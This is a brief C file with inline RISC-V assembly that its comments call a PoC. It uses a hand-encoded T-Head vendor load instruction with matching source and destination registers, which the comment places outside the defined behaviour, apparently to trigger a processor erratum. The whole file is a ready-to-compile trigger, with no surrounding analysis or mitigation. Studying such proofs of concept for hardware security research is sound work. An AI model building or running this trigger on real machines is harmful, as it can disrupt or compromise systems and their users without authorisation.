int __attribute__((naked)) __start() {
    // enable fpu
    asm volatile("li   x3, 0x802000\n\t"
                 "csrs mstatus,x3\n\t");
    asm volatile(
        // Load any valid address into a chosen register.
//         "lla t0, __start\n\t"
        "li t0, 0\n\t" // 0 is valid in this PoC

        // Execute any of
        // th.lbib, th.ldia, th.lbia, th.lwuia, th.lbuia, th.lbuib, th.ldib, th.lhuib, th.lwuib, th.lwib, th.lhuia, th.lhia, th.lwia, th.lhib
        // with result and source registers the same as above.
        //
        // "th.lbib t0, (t0), 0, 0\n\t"
        //          rd,  rs1
        // if (rs1 != rd) {
        //     rs1 := rs1 + (sign_extend(imm5) << imm2)
        //     rd := sign_extend(mem[rs1])
        // }
        ".fill 1, 4, 0x802c28b\n\t"

        // Do a CSR read on the chosen register.
        "frcsr t0\n\t"
        // And store the same register.
        "sd t0, 0(t0)\n\t");
    return 0;
}
